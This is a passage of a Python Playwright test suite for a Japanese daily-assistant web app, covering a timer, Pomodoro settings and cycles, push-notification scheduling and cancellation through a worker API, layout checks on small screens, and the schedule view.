        self.wait_calls(page, calls, 1)
        req = calls[0]
        self.assertEqual(req.url, self.WORKER + "/api/schedule")
        self.assertEqual(req.headers["authorization"], "Bearer tok.123")
        body = json.loads(req.post_data)
        self.assertEqual(body["key"], "timer")
        self.assertEqual(body["at"], self.timer_state(page)["running"]["endAt"])
        self.assertIs(body["notBefore"], True)  # 終わる前には届けない
        self.assert_wire_only(body)  # 本文と開く先は送らない（D-171 ④）
        local = self.notice(page, "timer")
        self.assertEqual(local["at"], body["at"])
        self.assertEqual(local["title"], "いちにちキィニチ")
        self.assertEqual(local["body"], "時間だ。……よくやった。手を止めろ。")
        self.assertTrue(local["url"].endswith("/index.html?source=webpush&trigger=timer_done.work&line=0&h=%s#timer" % page.evaluate("lineHash('時間だ。……よくやった。手を止めろ。')")), local["url"])
        page.wait_for_selector("#timer-when.is-ok", timeout=3_000)
        self.assertEqual([page.text_content("#timer-end"), page.is_visible("#timer-when svg"), page.text_content("#timer-notify")], ["10:25 に通知", True, ""])
        self.quit_timer(page)
        self.wait_calls(page, calls, 2)
        self.assertEqual(calls[1].url, self.WORKER + "/api/cancel")
        self.assertEqual(json.loads(calls[1].post_data), {"key": "timer"})

    def test_timer_cancels_reservation_when_finished_on_screen(self):
        # 画面を見ている間に終わったら、同じ知らせが後から届かないよう予約を取り消す
        calls = []
        page = self.routed_timer_page(calls)
        page.click("#timer-list li[data-id=brush] .task-main")
        self.wait_calls(page, calls, 1)
        page.clock.run_for(3 * 60_000 + 500)
        self.wait_calls(page, calls, 2)
        self.assertEqual([c.url.rsplit("/", 1)[1] for c in calls], ["schedule", "cancel"])
        self.assertTrue(page.is_visible("#timer-done"))

    def test_timer_keeps_reservation_when_finished_in_background(self):
        # 裏に回っている間に終わったら予約は残す（通知で知らせる）。画面に戻ったら取り消す
        calls = []
        page = self.routed_timer_page(calls)
        page.click("#timer-list li[data-id=brush] .task-main")
        self.wait_calls(page, calls, 1)
        page.evaluate("window.__vis = 'hidden'; document.dispatchEvent(new Event('visibilitychange'))")
        page.clock.run_for(3 * 60_000 + 500)
        page.wait_for_timeout(300)
        self.assertEqual(len(calls), 1)
        page.evaluate("window.__vis = 'visible'; document.dispatchEvent(new Event('visibilitychange'))")
        self.wait_calls(page, calls, 2)
        self.assertTrue(calls[1].url.endswith("/api/cancel"))
        self.assertTrue(page.is_visible("#timer-done"))

    def test_timer_notification_tap_fallback_opens_timer_view(self):
        # 通知のタップで画面の移動に失敗したとき（sw.js の open-url）も、タイマー画面を開く
        end = int(datetime(2026, 11, 9, 12, 40, 0).timestamp() * 1000)
        state = {"custom": [], "running": {"name": "休憩", "minutes": 5, "kind": "break", "endAt": end,
                                           "line": 0, "text": "休憩は終わりだ。戻るかどうかは任せる。", "notify": "ok"}}
        init = "localStorage.setItem('db.timer', %s)" % json.dumps(json.dumps(state))
        page = self.clock_page(12, 41, init_script=init)
        self.assertTrue(page.is_visible("#view-home"))
        page.evaluate("""navigator.serviceWorker.dispatchEvent(new MessageEvent('message', { data: {
          type: 'open-url', url: location.origin + '/index.html?source=webpush&trigger=timer_done.break&line=0#timer' } }))""")
        page.wait_for_selector("#timer-done", state="visible", timeout=3_000)
        self.assertEqual(page.text_content("#timer-done-line"), "休憩は終わりだ。戻るかどうかは任せる。")
        self.assertEqual(page.text_content("#bubble-text"), "休憩は終わりだ。戻るかどうかは任せる。")  # ホームのセリフも同じ

    def test_timer_shows_reason_when_reservation_fails(self):
        # 端末が未登録：送信サーバーは呼ばず、画面内の表示だけになることを伝える
        page = self.timer_page()
        page.click("#timer-list li[data-id=work] .task-main")
        page.wait_for_selector("#timer-notify:not(:empty)", timeout=3_000)
        self.assertEqual(page.text_content("#timer-notify"), "終わっても通知が届きません（この端末は送信サーバーに登録されていません。招待コードで登録してください）")
        self.assertEqual([page.text_content("#timer-end"), page.is_visible("#timer-when svg")], ["10:25 に終わる", False])  # 届かないのに「通知」と書かない
        self.assertEqual(page.text_content("#timer-rest"), "25:00")  # タイマー自体は動く
        # 送信サーバーが古い版（/api/schedule がない）
        calls = []
        page = self.routed_timer_page(calls, status=404, body='{"error":"Not found"}')
        page.click("#timer-list li[data-id=work] .task-main")
        page.wait_for_selector("#timer-notify:not(:empty)", timeout=3_000)
        self.assertIn("送信サーバーの更新が必要です", page.text_content("#timer-notify"))

    def test_timer_screen_gold_fill_touch_sizes_and_width(self):
        state = {"list": [{"id": "work", "name": "作業", "minutes": 25}, {"id": "x", "name": "とても長い名前のタイマーをここに入れておく三十字ちょうど", "minutes": 600}]}
        page = self.timer_page(state=state, size=(375, 667))
        self.assertEqual(page.evaluate(self.GOLD_FILLS), [])  # 待機は金の塗りなし（ポモドーロを目立たせすぎない）
        self.assertTrue(page.is_hidden("#timer-tasks-open"))
        sizes = page.eval_on_selector_all("#timer-idle button:not([hidden])", "els => els.map(e => { const r = e.getBoundingClientRect(); return [e.id || e.className, r.width, r.height]; })")
        self.assertEqual([x for x in sizes if x[1] < 44 or x[2] < 44], [])
        self.assertTrue(all(h >= 52 for c, w, h in sizes if "task-main" in c or "timer-edit" in c), sizes)
        self.assertLessEqual(page.evaluate("document.documentElement.scrollWidth"), 375)
        page.click("#timer-new-open")
        self.assertEqual(page.evaluate(self.GOLD_FILLS), ["timer-new-save"])
        fonts = page.eval_on_selector_all("#timer-sheet input, #pomo-sheet input", "els => els.map(e => parseFloat(getComputedStyle(e).fontSize))")
        self.assertTrue(all(sz >= 16 for sz in fonts), fonts)
        self.assertLessEqual(page.eval_on_selector("#timer-new-save", "e => e.getBoundingClientRect().bottom"), 667)  # 保存まで見える
        page.click("#timer-new-cancel")
        page.click("#timer-list li[data-id=work] .task-main")
        self.assertEqual(page.evaluate(self.GOLD_FILLS), [])  # 動いている間は金の塗りなし
        self.assertEqual(page.eval_on_selector("#timer-rest", "e => getComputedStyle(e).fontVariantNumeric"), "tabular-nums")
        self.assertLessEqual(page.evaluate("document.documentElement.scrollWidth"), 375)
        page.clock.run_for(25 * 60_000 + 500)
        self.assertEqual(page.evaluate(self.GOLD_FILLS), ["timer-close"])

    def test_timer_buttons_stay_in_place_and_above_tabbar_on_se(self):
        """iPhone SE でもボタンが下のタブに隠れない。一言の行数・一時停止で、ボタンの位置が動かない（D-206・D-208）"""
        page = self.routed_timer_page([])
        page.set_viewport_size({"width": 375, "height": 667})
        box = lambda: page.eval_on_selector("#timer-pause", "e => { const r = e.getBoundingClientRect(); return [Math.round(r.top), Math.round(r.bottom)]; }")
        tab = page.eval_on_selector(".tabbar", "e => e.getBoundingClientRect().top")
        for start in ("#timer-list li[data-id=work] .task-main", "#pomo-start"):
            page.click(start)
            page.wait_for_selector("#timer-when.is-ok", timeout=3_000)
            first = box()
            self.assertLessEqual(first[1], tab, start)
            for text in ("短い。", "少し長い一言のときのために、二行ぶんの場所を空けておく。"):
                page.evaluate("(t) => { document.getElementById('timer-say-line').textContent = t; }", text)
                self.assertEqual(box(), first, text)
            page.click("#timer-pause")
            self.assertEqual(box(), first)
            self.quit_timer(page)

    def test_timer_say_is_as_thick_as_other_screens(self):
        """タイマーの一言の面は、ほかの画面の一言と同じ高さ（1行の文で2行ぶんにふくらまない）。一言を出さない設定では、空きも残さない（D-271）"""
        page = self.routed_timer_page([])
        put = "(id) => { document.getElementById(id).textContent = '短い。'; return document.getElementById(id).closest('.dialogue').getBoundingClientRect().height; }"
        idle = page.evaluate(put, "timer-say-line")
        page.click("#timer-list li[data-id=work] .task-main")
        running = page.evaluate(put, "timer-say-line")
        gap = page.evaluate("document.getElementById('timer-running').getBoundingClientRect().top - document.querySelector('#view-timer h1').getBoundingClientRect().bottom")
        self.assertEqual(page.evaluate("() => { document.body.classList.add('no-screen-lines'); return document.querySelector('.timer-say-room').getBoundingClientRect().height; }"), 0)
        page.evaluate("document.body.classList.remove('no-screen-lines')")
        self.assertGreater(gap, running)
        self.quit_timer(page)
        page.evaluate("location.hash = '#tasks'")
        self.assertEqual([idle, running], [page.evaluate(put, "tasks-say-line")] * 2)

    def test_timer_failure_reason_is_visible_on_se(self):
        """通知が届かない理由は、iPhone SE でも下のタブに隠れずに読める（D-208）"""
        page = self.timer_page(size=(375, 667))
        tab = page.eval_on_selector(".tabbar", "e => e.getBoundingClientRect().top")
        for start in ("#timer-list li[data-id=work] .task-main", "#pomo-start"):
            page.click(start)
            page.wait_for_selector("#timer-notify:not(:empty)", timeout=3_000)
            self.assertLessEqual(page.eval_on_selector("#timer-notify", "e => e.getBoundingClientRect().bottom"), tab, start)
            page.click("#timer-pause")
            self.assertEqual(page.text_content("#timer-notify"), "")  # 止めている間は出さない
            self.quit_timer(page)

    # ---------- ポモドーロ（D-207・D-208） ----------
    def pomo_state(self, page):
        return json.loads(page.evaluate("localStorage.getItem('db.pomodoro')"))

    def pomo_conf(self, page, **conf):
        """ポモドーロの設定を画面から変える"""
        page.click("#pomo-open")
        for key in ("work", "short", "long", "rounds"):
            if key in conf:
                page.fill("#pomo-" + key, str(conf[key]))
        for key, sel in (("auto_break", "#pomo-auto-break"), ("auto_work", "#pomo-auto-work")):
            if key in conf and (page.get_attribute(sel, "aria-checked") == "true") != conf[key]:
                page.click(sel)
        page.click("#pomo-save")
        self.assertTrue(page.is_hidden("#pomo-form"))

    def pomo_now(self, page):
        """今の時間の名前・残り・回数の印（済＝終わった、今＝今している、・＝これから）・主ボタン"""
        marks = page.evaluate("[...document.querySelectorAll('#pomo-cycle i')].map(e => ({ done: '済', now: '今', next: '・' })[e.dataset.state]).join('')")
        return [page.text_content("#timer-name"), page.text_content("#timer-rest"), marks, page.text_content("#timer-pause-text")]

    def test_pomodoro_panel_is_always_one_and_opens_settings(self):
        page = self.timer_page(state={"list": []})
        top = page.eval_on_selector("#pomo-start", "e => e.getBoundingClientRect().top")
        self.assertEqual(page.text_content("#pomo-sum"), "作業 25分 ・ 休憩 5分")  # 長い休憩と回数は、設定の画面だけ（D-208）
        self.assertEqual(page.get_attribute("#pomo-start", "aria-label"), "ポモドーロを開始。作業 25分、休憩 5分")
        page.evaluate("""() => { const s = JSON.parse(localStorage['db.timer']);
          s.list = Array.from({ length: 30 }, (_, i) => ({ id: 'i' + i, name: 'タイマー' + i, minutes: 5 })); localStorage['db.timer'] = JSON.stringify(s); Timer.render(); }""")
        self.assertEqual(len(self.timer_rows(page)), 30)
        self.assertEqual(page.eval_on_selector("#pomo-start", "e => e.getBoundingClientRect().top"), top)  # 登録の数で位置が変わらない
        # 設定：はじめの値。自動で始めるのは、どちらもオン（D-215）
        page.click("#pomo-open")
        self.assertEqual([page.input_value("#pomo-" + k) for k in ("work", "short", "long", "rounds")], ["25", "5", "15", "4"])
        self.assertEqual([page.get_attribute(s, "aria-checked") for s in ("#pomo-auto-break", "#pomo-auto-work")], ["true", "true"])
        self.assertEqual(page.evaluate(self.GOLD_FILLS), ["pomo-save"])
        # − ＋ と、範囲の外
        plus = lambda k, d: page.click(f"#pomo-form .stepper:has(#pomo-{k}) button:{'first' if d < 0 else 'last'}-of-type")
        plus("work", 1)
        self.assertEqual(page.input_value("#pomo-work"), "30")
        page.fill("#pomo-work", "23")
        plus("work", -1)
        self.assertEqual(page.input_value("#pomo-work"), "20")
        page.fill("#pomo-short", "1")
        plus("short", -1)
        self.assertEqual(page.input_value("#pomo-short"), "1")
        for key, bad, text in (("work", "0", "作業は1〜180分"), ("rounds", "13", "長い休憩までの作業は1〜12回"), ("long", "", "長い休憩は1〜180分"), ("short", "2.5", "休憩は1〜180分")):
            before = page.input_value("#pomo-" + key)
            page.fill("#pomo-" + key, bad)
            page.click("#pomo-save")
            self.assertIn(text, page.text_content("#pomo-conf-status"))
            page.fill("#pomo-" + key, before)
        page.fill("#pomo-rounds", "3")
        page.click("#pomo-auto-break")  # 2つのスイッチは別々
        page.click("#pomo-save")
        self.assertTrue(page.is_hidden("#pomo-form"))
        page.reload()  # 設定は残る
        page.wait_for_function("dialogue !== null")
        self.assertEqual(self.pomo_state(page)["conf"], {"work": 20, "short": 1, "long": 15, "rounds": 3, "autoBreak": False, "autoWork": True})
        self.assertEqual(page.text_content("#pomo-sum"), "作業 20分 ・ 休憩 1分")
        page.click("#pomo-open")
        page.fill("#pomo-work", "99")
        page.click("#pomo-cancel")
        self.assertEqual(page.text_content("#pomo-sum"), "作業 20分 ・ 休憩 1分")  # やめたら変えない

    def test_pomodoro_waits_at_each_change_when_auto_is_off(self):
        """自動で始めるがオフ：終わるたびに待ち、自分で次を始める。2回目の作業で長い休憩、そのあとは次のまとまりの1回目"""
        page = self.timer_page()
        self.pomo_conf(page, rounds=2, auto_break=False, auto_work=False)
        page.click("#pomo-start")
        self.assertEqual(self.pomo_now(page), ["作業", "25:00", "今・", "一時停止"])
        self.assertEqual(page.text_content("#timer-end"), "10:25 に終わる")
        self.assertEqual([page.get_attribute("#pomo-cycle", k) for k in ("role", "aria-label")], ["img", "作業 2回のうち1回目"])
        page.clock.run_for(25 * 60_000 + 500)
        self.assertEqual(self.pomo_now(page), ["休憩", "05:00", "済・", "休憩を始める"])  # 見出しは、次にすること
        self.assertEqual([page.text_content("#timer-end"), page.is_visible("#timer-stop"), page.get_attribute("#pomo-cycle", "aria-label")], ["", True, "作業 2回のうち1回が終了"])
        self.assertEqual(page.evaluate(self.GOLD_FILLS), ["timer-pause"])
        self.assertEqual(self.visible_says(page, "timer"), ["時間だ。……よくやった。手を止めろ。"])
        page.clock.run_for(3 * 60_000)  # 待っている間は進まない
        self.assertEqual(page.text_content("#timer-rest"), "05:00")
        page.click("#timer-pause")
        self.assertEqual(self.pomo_now(page), ["休憩", "05:00", "済・", "一時停止"])
        self.assertEqual(self.visible_says(page, "timer"), ["今は休め。時間は俺が見てる。"])  # 休憩の間は、休憩のセリフ
        page.clock.run_for(5 * 60_000 + 500)
        self.assertEqual(self.pomo_now(page), ["作業", "25:00", "済今", "作業を始める"])
        self.assertEqual(self.visible_says(page, "timer"), ["休憩は終わりだ。戻るかどうかは任せる。"])
        page.click("#timer-pause")
        self.assertEqual(self.pomo_now(page), ["作業", "25:00", "済今", "一時停止"])
        page.clock.run_for(25 * 60_000 + 500)
        self.assertEqual(self.pomo_now(page), ["長い休憩", "15:00", "済済", "長い休憩を始める"])
        page.click("#timer-pause")
        self.assertEqual(self.pomo_now(page), ["長い休憩", "15:00", "済済", "一時停止"])
        page.clock.run_for(15 * 60_000 + 500)
        self.assertEqual(self.pomo_now(page), ["作業", "25:00", "今・", "作業を始める"])
        page.click("#timer-pause")
        self.assertEqual(self.pomo_now(page)[2], "今・")

    def test_pomodoro_old_default_moves_to_auto_once(self):
        """版 7（D-215）：前の初期設定（両方オフ）のままの端末はオンに。片方でもオンなら変えない。時間・回数と、動いている回はそのまま。あとでオフにしたら、そのまま残る"""
        def opened(conf, run=None):
            init = ("if (!localStorage.getItem('db.meta')) { localStorage.setItem('db.meta', JSON.stringify({ schema: 6 })); localStorage.setItem('db.pomodoro', %s); }"
                    % json.dumps(json.dumps({"conf": conf, "run": run})))
            page = self.clock_page(10, 0, "#timer", init_script=init)
            return page, self.pomo_state(page)
        base = {"work": 50, "short": 10, "long": 20, "rounds": 3}
        paused = {"phase": "work", "state": "paused", "minutes": 50, "left": 600_000, "pausedAt": 1, "done": 1, "ended": None, "endedAt": None, "ahead": 0}
        page, state = opened({**base, "autoBreak": False, "autoWork": False}, paused)
        self.assertEqual(state["conf"], {**base, "autoBreak": True, "autoWork": True})
        self.assertEqual([state["run"]["left"], state["run"]["done"], page.text_content("#timer-rest")], [600_000, 1, "10:00"])
        page = opened({**base, "autoBreak": False, "autoWork": False})[0]
        self.pomo_conf(page, auto_break=False, auto_work=False)
        page.reload()
        page.wait_for_function("dialogue !== null")
        self.assertEqual(self.pomo_state(page)["conf"], {**base, "autoBreak": False, "autoWork": False})
        self.assertEqual(opened({**base, "autoBreak": True, "autoWork": False})[1]["conf"], {**base, "autoBreak": True, "autoWork": False})

    def test_pomodoro_auto_switches_are_independent(self):
        """休憩だけ自動・作業だけ自動・両方自動"""
        page = self.timer_page()
        self.pomo_conf(page, auto_break=True, auto_work=False)
        page.click("#pomo-start")
        page.clock.run_for(25 * 60_000 + 500)
        self.assertEqual(self.pomo_now(page)[::3], ["休憩", "一時停止"])  # 押さなくても休憩に入る
        self.assertEqual(page.text_content("#timer-end"), "10:30 に終わる")
        self.assertEqual(self.visible_says(page, "timer"), ["今は休め。時間は俺が見てる。"])
        page.clock.run_for(5 * 60_000)
        self.assertEqual(self.pomo_now(page)[::3], ["作業", "作業を始める"])  # 次の作業は待つ
        self.quit_timer(page)
        self.pomo_conf(page, auto_break=False, auto_work=True)
        page.click("#pomo-start")
        page.clock.run_for(25 * 60_000 + 500)
        self.assertEqual(self.pomo_now(page)[::3], ["休憩", "休憩を始める"])  # 休憩は待つ
        page.click("#timer-pause")
        page.clock.run_for(5 * 60_000 + 500)
        self.assertEqual(self.pomo_now(page), ["作業", "25:00", "済今・・", "一時停止"])
        self.quit_timer(page)
        self.pomo_conf(page, auto_break=True, auto_work=True)
        page.click("#pomo-start")
        page.clock.run_for(3 * 30 * 60_000 + 500)
        self.assertEqual(self.pomo_now(page)[::2], ["作業", "済済済今"])
        page.clock.run_for(25 * 60_000)
        self.assertEqual(self.pomo_now(page)[::2], ["長い休憩", "済済済済"])
        page.clock.run_for(15 * 60_000)
        self.assertEqual(self.pomo_now(page)[2:], ["今・・・", "一時停止"])

    def test_pomodoro_pause_resume_quit_and_counts(self):
        """一時停止で回数は進まない・残りも減らない。途中で終了した作業は数えず、次は1回目から"""
        page = self.timer_page()
        self.pomo_conf(page, auto_break=False, auto_work=False)
        page.click("#pomo-start")
        page.clock.run_for(10 * 60_000)
        page.click("#timer-pause")
        self.assertEqual([page.text_content("#timer-end"), page.text_content("#timer-pause-text")], ["一時停止中", "再開"])
        page.clock.run_for(60 * 60_000)
        self.assertEqual([page.text_content("#timer-rest"), self.pomo_state(page)["run"]["done"]], ["15:00", 0])
        page.reload()
        page.wait_for_function("dialogue !== null")
        self.assertEqual([page.text_content("#timer-rest"), page.text_content("#timer-end")], ["15:00", "一時停止中"])
        page.click("#timer-pause")
        page.clock.run_for(14 * 60_000)
        self.assertEqual(self.pomo_now(page)[::3], ["作業", "一時停止"])
        page.clock.run_for(61_000)
        self.assertEqual([self.pomo_now(page)[3], self.pomo_state(page)["run"]["done"]], ["休憩を始める", 1])  # 最後まで進んだ分だけ数える
        page.click("#timer-pause")
        self.quit_timer(page)
        self.assertIsNone(self.pomo_state(page)["run"])
        page.click("#pomo-start")
        self.assertEqual(self.pomo_now(page)[2], "今・・・")

    def test_pomodoro_notifications_follow_state(self):
        """切り替わりの通知：この先の分を予約し、一時停止・終了・画面で見た分は取り消す。本文は端末の控えにだけ置く"""
        calls = []
        sent = lambda name: [json.loads(c.post_data) for c in calls if c.url.endswith("/api/" + name)]
        page = self.routed_timer_page(calls)
        self.pomo_conf(page, auto_break=False, auto_work=False)
        page.click("#pomo-start")
        self.wait_calls(page, calls, 1)
        page.wait_for_selector("#timer-when.is-ok", timeout=3_000)
        run = self.pomo_state(page)["run"]
        first = sent("schedule")[0]
        self.assertEqual([len(calls), first["at"], first["notBefore"]], [1, run["endAt"], True])  # 自動で進まないので1つだけ
        self.assertTrue(first["key"].startswith("pomo:"))
        self.assert_wire_only(first)
        local = self.notice(page, first["key"])
        self.assertEqual([local["title"], local["body"]], ["いちにちキィニチ", "時間だ。……よくやった。手を止めろ。\n次は休憩 5分"])
        self.assertRegex(local["url"], r"/index\.html\?source=webpush&trigger=timer_done\.work&line=0&h=\w+#timer$")
        page.click("#timer-pause")
        self.wait_calls(page, calls, 2)
        self.assertEqual(sent("cancel"), [{"key": first["key"]}])
        page.clock.run_for(60_000)
        page.click("#timer-pause")
        self.wait_calls(page, calls, 3)
        self.assertAlmostEqual(sent("schedule")[1]["at"], run["endAt"] + 60_000, delta=3_000)  # 止めていた分だけ後ろへ
        self.quit_timer(page)
        self.wait_calls(page, calls, 4)
        self.assertEqual(sent("cancel")[-1], {"key": sent("schedule")[1]["key"]})
        # 休憩も自動で始める：作業の終わりと、休憩の終わりの2つ
        self.pomo_conf(page, auto_break=True)
        page.click("#pomo-start")
        self.wait_calls(page, calls, 6)
        page.wait_for_selector("#timer-when.is-ok", timeout=3_000)
        work, rest = sorted(sent("schedule")[2:], key=lambda x: x["at"])
        self.assertEqual(rest["at"], work["at"] + 5 * 60_000)
        self.assertEqual([self.notice(page, x["key"])["body"].split("\n")[1] for x in (work, rest)], ["休憩 5分を開始", "次は作業 25分"])
        # 画面を見ている間に切り替わったら、その分は取り消す（同じ知らせを2回出さない）
        page.clock.run_for(25 * 60_000 + 500)
        self.wait_calls(page, calls, 7)
        self.assertEqual(sent("cancel")[-1], {"key": work["key"]})
        # 終了したら、残りも取り消す
        self.quit_timer(page)
        self.wait_calls(page, calls, 8)
        self.assertEqual(sent("cancel")[-1], {"key": rest["key"]})
        page.wait_for_function("localStorage.getItem('db.pomoNotify') === '{}'", timeout=3_000)

    def test_pomodoro_catches_up_after_background_and_limits_unattended(self):
        """閉じている間に進んだ分に、開いたとき追いつく。見ないまま自動で進むのは16回までで、通知もそこまで"""
        calls = []
        sent = lambda name: [json.loads(c.post_data) for c in calls if c.url.endswith("/api/" + name)]
        page = self.routed_timer_page(calls)
        self.pomo_conf(page, auto_break=True, auto_work=True)
        page.click("#pomo-start")
        self.wait_calls(page, calls, 17)
        page.wait_for_selector("#timer-when.is-ok", timeout=3_000)
        page.wait_for_timeout(200)
        at = sorted(x["at"] for x in sent("schedule"))
        start = at[0] - 25 * 60_000
        self.assertEqual([(x - start) // 60_000 for x in at[:9]], [25, 30, 55, 60, 85, 90, 115, 130, 155])  # 4回目のあとは長い休憩
        self.assertEqual(len(at), 17)  # 送信サーバーの予約は1端末50件まで
        # 裏に回って57分：通知はそのまま届ける（取り消さない）。戻ると3回目の作業の途中ではなく、2回目のあとの休憩
        page.evaluate("window.__vis = 'hidden'; document.dispatchEvent(new Event('visibilitychange'))")
        page.clock.fast_forward(57 * 60_000)
        page.clock.run_for(500)
        page.wait_for_timeout(300)
        self.assertEqual(sent("cancel"), [])
        page.evaluate("window.__vis = 'visible'; document.dispatchEvent(new Event('visibilitychange'))")
        self.assertEqual(self.pomo_now(page)[::2], ["休憩", "済済・・"])
        self.assertRegex(page.text_content("#timer-rest"), r"^0(3:00|2:5\d)$")
        self.wait_calls(page, calls, 21)  # 見たので、3つ先まで足す（＋直前に終わった分の取り消し）
        # 閉じて（読み込み直して）8時間：16回進んだところで待っている
        page.evaluate("window.__vis = 'hidden'; document.dispatchEvent(new Event('visibilitychange'))")
        page.clock.fast_forward(8 * 3600_000)
        page.reload()
        page.wait_for_function("dialogue !== null")
        self.assertRegex(page.text_content("#timer-pause-text"), "を始める$")
        self.assertEqual(self.pomo_state(page)["run"]["state"], "ready")
        # 通知から開いても、同じ画面に入る
        self.assertTrue(page.is_visible("#timer-running"))

    def test_pomodoro_retries_reservations_that_failed(self):
        """通信できなかった予約・取り消しは、表示に戻ったときにやり直す"""
        ok = {"v": False}
        calls = []
        page = self.routed_timer_page(calls, handler=self.worker_handler(calls, lambda path, method: (200, '{"ok":true,"subscribed":true}') if method == "GET" or ok["v"] else None))
        page.click("#pomo-start")
        page.wait_for_selector("#timer-notify:not(:empty)", timeout=3_000)
        self.assertIn("終わっても通知が届きません", page.text_content("#timer-notify"))
        back = "document.dispatchEvent(new Event('visibilitychange'))"
        ok["v"] = True
        page.evaluate(back)
        page.wait_for_selector("#timer-when.is-ok", timeout=3_000)
        ok["v"] = False
        page.click("#timer-pause")
        page.wait_for_timeout(300)
        self.assertEqual(len(json.loads(page.evaluate("localStorage.getItem('db.pomoNotify')"))), 17)  # 取り消し待ちを覚えている（はじめから自動なので、先の16回分まで）
        ok["v"] = True
        page.evaluate(back)
        page.wait_for_function("localStorage.getItem('db.pomoNotify') === '{}'", timeout=3_000)

    def test_pomodoro_and_timer_never_run_together(self):
        """動くのは合わせて1つ。タスクから始めるときは、確かめてからポモドーロを終える。画面を移っても続く"""
        tasks = [{"id": "a", "title": "資料", "due": None, "done": False, "createdAt": 1, "subtasks": []}]
        page = self.clock_page(10, 0, "#timer", init_script="localStorage.setItem('db.tasks', %s);" % json.dumps(json.dumps(tasks)))
        page.click("#pomo-start")
        self.assertTrue(page.is_hidden("#timer-idle"))  # 動いている間は、一覧から別のタイマーを始められない
        page.clock.run_for(3 * 60_000)
        page.evaluate("location.hash = '#tasks'")
        page.clock.run_for(2 * 60_000)
        page.click("#task-list li[data-id=a] .task-main")
        page.click("#task-act-start")
        self.assertIn("動いているタイマー「ポモドーロ」を終了して", page.text_content("#confirm-text"))
        page.click("#confirm-cancel")
        page.evaluate("location.hash = '#timer'")
        self.assertRegex(page.text_content("#timer-name") + page.text_content("#timer-rest"), r"^作業(20:00|19:5\d)$")  # 画面を移っても進んでいる
        page.evaluate("location.hash = '#tasks'")
        page.click("#task-list li[data-id=a] .task-main")
        page.click("#task-act-start")
        page.click("#confirm-ok")
        page.wait_for_function("document.getElementById('timer-name').textContent === '資料'", timeout=3_000)
        self.assertTrue(page.is_hidden("#pomo-cycle"))
        self.assertIsNone(self.pomo_state(page)["run"])
        self.assertEqual(page.evaluate("Timer.runningName()"), "資料")

    def test_pomodoro_screen_fits_se(self):
        page = self.timer_page(size=(375, 667))
        self.pomo_conf(page, work=90, rounds=12)
        self.assertLessEqual(page.evaluate("document.documentElement.scrollWidth"), 375)
        page.click("#pomo-start")
        page.clock.run_for(60_000)
        self.assertEqual(page.text_content("#timer-rest"), "1:29:00")
        self.assertLessEqual(page.evaluate("document.documentElement.scrollWidth"), 375)
        page.click("#timer-pause")  # 「終了」「再開」の両方が出ている形で測る
        r = page.evaluate("""() => { const b = (s) => document.querySelector(s).getBoundingClientRect(); const d = b('.timer-dial'), t = b('#timer-rest');
          return [t.width < d.width * 0.8, Math.min(...[...document.querySelectorAll('#timer-running button')].map((e) => Math.min(e.getBoundingClientRect().width, e.getBoundingClientRect().height)))]; }""")
        self.assertEqual([r[0], r[1] >= 44], [True, True])  # 時間は輪の中、押す所は44px以上
        marks = page.evaluate("(() => { const b = (e) => e.getBoundingClientRect(); const m = [...document.querySelectorAll('#pomo-cycle i')].map(b); return [m.length, m[0].left >= 0, m[11].right <= 375, m[0].top === m[11].top]; })()")
        self.assertEqual(marks, [12, True, True, True])  # いちばん多い12回でも、1行に並ぶ
        self.quit_timer(page)
        page.click("#pomo-open")
        sizes = page.eval_on_selector_all("#pomo-sheet button", "els => els.map(e => { const r = e.getBoundingClientRect(); const n = (v) => Math.round(v * 100) / 100; return [e.id || e.dataset.step, n(r.width), n(r.height)]; })")
        self.assertEqual([x for x in sizes if x[1] < 44 or x[2] < 44], [])
        self.assertLessEqual(page.eval_on_selector("#pomo-save", "e => e.getBoundingClientRect().bottom"), 667)

    # ---------- 予定画面（D-026 ④, D-030, D-032） ----------
    def schedule_page(self, hour=10, minute=0, day=9, size=(393, 852), mode=None, events=None):
        """events：最初から入れておく予定（db.events の形。D-165）"""
        init = "localStorage.setItem('schedule.view', '%s');" % mode if mode else ""
        if events is not None:
            init += "localStorage.setItem('db.events', %s);" % json.dumps(json.dumps(events))
        page = self.clock_page(hour, minute, "#schedule", day=day, size=size, init_script=init or None)
        page.wait_for_selector("#view-schedule", state="visible", timeout=3_000)
        return page

    ROWS = """els => els.map(e => [
      e.querySelector('.schedule-time').textContent, e.querySelector('.schedule-title').textContent,
      e.classList.contains('past'), e.classList.contains('next'),
      e.querySelector('.schedule-rest') ? e.querySelector('.schedule-rest').textContent : null])"""

    def show_day(self, page, date):
        """予定の「1日」でその日を見せる（リストはなくした。D-109）"""
        page.evaluate("(d) => Schedule.showDay(d)", date)

    def open_routines(self, page, date):
        """その日の「毎日の時刻 ◯件」の行を開く（毎日の時刻はいつも1行にまとめる。D-169）"""
        btn = f"#schedule-days .schedule-day[data-date='{date}'] .routine-summary-btn"
        if page.query_selector(btn) and page.get_attribute(btn, "aria-expanded") == "false":
            page.click(btn)

    def schedule_rows(self, page, date):
        """その日の行（毎日の時刻は開いた中身。まとめた行そのものは除く）"""
        self.show_day(page, date)
        self.open_routines(page, date)
        return page.eval_on_selector_all(f"#schedule-days .schedule-day[data-date='{date}'] .schedule-row:not(.routine-summary)", self.ROWS)

    def test_schedule_routine_rows_are_quieter_than_events(self):
        """毎日の時刻の行は細く小さく一段弱い色、予定は太く大きく。名前の頭はそろい、行の高さは変えない（D-064 ②、CR-G06）"""
        page = self.schedule_page(events=TEST_EVENTS)
        self.show_day(page, "2026-11-14")
        self.open_routines(page, "2026-11-14")
        rows = page.eval_on_selector_all("#schedule-days .schedule-day[data-date='2026-11-14'] .schedule-row:not(.routine-summary)", """els => els.map(e => {
          const t = getComputedStyle(e.querySelector('.schedule-time'));
          return [e.querySelector('.schedule-title').firstChild.textContent, e.classList.contains('routine-row-item'), t.fontWeight, parseFloat(t.fontSize), t.color,
            Math.round(e.querySelector('.schedule-title').getBoundingClientRect().left), e.getBoundingClientRect().height]; })""")
        by = {r[0]: r for r in rows}
        routine, event, allday = by["朝食"], by["買い出し"], by["部屋の片づけ"]
        self.assertTrue(routine[1])
        self.assertFalse(event[1])
        self.assertEqual(routine[2], "400")
        self.assertEqual(event[2], "700")
        self.assertLess(routine[3], event[3])
        self.assertNotEqual(routine[4], event[4])  # 色も変える（太さ・大きさだけに頼らない）
        self.assertEqual({r[5] for r in rows if not r[1]}, {event[5]})  # 名前の頭がそろう（終日の行も）
        self.assertEqual({r[5] for r in rows if r[1]}, {routine[5]})  # 開いた毎日の時刻は、少し右に寄せてそろえる
        self.assertGreaterEqual(min(r[6] for r in rows), 52)  # 行の高さは変えない（詰めない）
        self.assertIsNotNone(allday)

